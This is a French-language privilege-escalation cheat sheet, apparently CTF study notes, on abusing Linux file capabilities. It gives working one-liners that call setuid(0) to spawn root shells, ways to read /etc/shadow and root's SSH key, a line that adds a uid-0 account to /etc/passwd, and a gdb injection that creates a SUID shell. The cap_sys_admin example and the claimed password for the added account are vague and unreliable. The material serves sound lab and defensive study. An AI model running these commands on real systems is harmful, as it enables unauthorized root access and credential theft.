# Linux Capabilities — Linux PrivEsc

> Les capabilities découpent les privilèges root en unités fines. Un binaire peut avoir juste ce qu'il faut pour devenir root (ex: `cap_setuid`) sans être SUID. Souvent oublié à l'énumération.

## 1. Énumération

```bash
getcap -r / 2>/dev/null
# sortie typique:
# /usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
# /usr/bin/tar = cap_dac_read_search+ep
```

Décoder les flags :
- `e` = effective (active)
- `p` = permitted (autorisée)
- `i` = inheritable
- `+ep` est le cas le plus exploitable

## 2. Schéma

```
getcap -r / 2>/dev/null
        │
        ├─ cap_setuid+ep sur interpréteur/binaire ──> setuid(0) -> shell root
        ├─ cap_dac_read_search+ep ──────────────────> lire tout fichier (shadow/id_rsa)
        ├─ cap_dac_override+ep ─────────────────────> lire/écrire en ignorant permissions
        ├─ cap_sys_admin+ep ────────────────────────> quasi root (mount, etc.)
        ├─ cap_sys_ptrace+ep ───────────────────────> injecter dans process root
        ├─ cap_net_bind_service+ep ─────────────────> bind port bas (faible seul)
        └─ cap_chown/cap_fowner+ep ─────────────────> changer ownership/perms
```

## 3. Capabilities critiques

| Capability | Impact | Exploitation typique |
|---|---|---|
| `cap_setuid` | changer UID process | `setuid(0)` -> `/bin/sh` |
| `cap_setgid` | changer GID | pivoter groupe |
| `cap_dac_read_search` | bypass lecture/dir traversal | lire `/etc/shadow`, clés SSH |
| `cap_dac_override` | bypass permissions read/write/exec | modifier `/etc/passwd` |
| `cap_sys_admin` | énorme (mount, bpf, etc.) | mount, escape, multiples abus |
| `cap_sys_ptrace` | ptrace sur process | injection dans process root |
| `cap_sys_module` | charger modules kernel | module malveillant |
| `cap_net_admin` | config réseau | sniff/MITM local (pivot) |

## 4. Cas A — `cap_setuid+ep` (root direct)

### Exemple réel : HTB *Cap*
```bash
$ getcap -r / 2>/dev/null
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```
Exploitation :
```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

### Autres interpréteurs
```bash
# python3
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# perl
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'

# ruby
ruby -e 'Process::Sys.setuid(0); exec "/bin/sh"'

# node
node -e 'process.setuid(0); require("child_process").spawn("/bin/sh", {stdio:[0,1,2]})'

# php
php -r "posix_setuid(0); system('/bin/sh');"

# tar (gtfobins cap) - moins direct, dépend
```

### Binaire custom avec cap_setuid
Même principe : s'il peut appeler `setuid(0)` ou s'il est un interpréteur, game over.

## 5. Cas B — `cap_dac_read_search+ep` (lecture arbitraire)

### Exemple : tar avec cap_dac_read_search
```bash
$ getcap -r / 2>/dev/null
/usr/bin/tar = cap_dac_read_search+ep
```
Lire `/etc/shadow` :
```bash
tar -czf /tmp/shadow.tar.gz /etc/shadow
mkdir -p /tmp/out && tar -xf /tmp/shadow.tar.gz -C /tmp/out
cat /tmp/out/etc/shadow
```

Lire une clé SSH root :
```bash
tar -czf /tmp/key.tar.gz /root/.ssh/id_rsa
tar -xf /tmp/key.tar.gz -C /tmp
chmod 600 /tmp/root/.ssh/id_rsa
ssh -i /tmp/root/.ssh/id_rsa root@localhost
```

### Avec python3 cap_dac_read_search
```bash
python3 -c "print(open('/etc/shadow').read())"
```

## 6. Cas C — `cap_dac_override+ep` (écriture arbitraire)

Permet d'ignorer les permissions fichier.

```bash
# python avec cap_dac_override: ajouter un user root
python3 -c "open('/etc/passwd','a').write('pwned:$1$pwn$V6m3y1qKzP7xQ1m8mQw8p0:0:0:root:/root:/bin/bash\n')"
su pwned
# mdp: pwned123 (selon hash)
```

Autres cibles d'écriture :
- `/etc/sudoers.d/pwn` 
- `~/.ssh/authorized_keys` de root
- `/etc/crontab` (ajouter job root) si parsé correctement

## 7. Cas D — `cap_sys_ptrace+ep` (injection process)

Si python/gdb a `cap_sys_ptrace`, on peut s'attacher à un process root et injecter une commande.
```bash
# Exemple conceptuel (nécessite un process root cible)
# utiliser python + ctypes pour ptrace, ou gdb pour appeler system()
gdb -p <PID_root_process> -batch -ex 'call system("cp /bin/bash /tmp/rb && chmod +s /tmp/rb")'
```

Pratique sur CTF : chercher un process root intéressant (`python3` root, `sshd`, etc.).

## 8. Cas E — `cap_sys_admin+ep`

Très puissant (proche root). Exemples d'abus :
- monter un filesystem
- manipuler mounts pour exposer host (contexte container)

```bash
# si python a cap_sys_admin (exemple)
# monter la partition root
mkdir /tmp/mnt
python3 -c "import os; os.mkdir('/tmp/mnt',0o755)" 2>/dev/null
# selon contexte: mount /dev/sda1 /tmp/mnt puis lire/écrire
```

Cas dépendant de l'environnement (natif vs container). À traiter au cas par cas.

## 9. Cas réel / plateformes

- **HTB Cap** : `python3.8 = cap_setuid,...` => root direct. Machine emblématique sur ce vecteur.
- **THM Linux PrivEsc** : section capabilities.
- **PG/HTB variées** : `tar` avec `cap_dac_read_search` pour lire shadow.

## 10. Erreurs fréquentes

- Oublier `getcap -r / 2>/dev/null` (beaucoup ne le font pas).
- Voir `cap_net_bind_service` seul et croire que c'est privesc (ça ne l'est pas, sauf chaîne spécifique).
- Ne pas combiner avec GTFOBins (chercher le binaire + "capabilities").

## 11. Checklist

```text
[ ] getcap -r / 2>/dev/null
[ ] Identifier la capability et le binaire
[ ] Binaire interpréteur ? (python/perl/ruby/node/php) -> setuid(0)
[ ] cap_dac_read_search ? -> lire /etc/shadow, /root/.ssh/id_rsa
[ ] cap_dac_override ? -> modifier /etc/passwd ou sudoers
[ ] Vérifier GTFOBins section "Capabilities"
```

## Références
- https://gtfobins.github.io/#+capabilities
- https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#capabilities
- https://man7.org/linux/man-pages/man7/capabilities.7.html
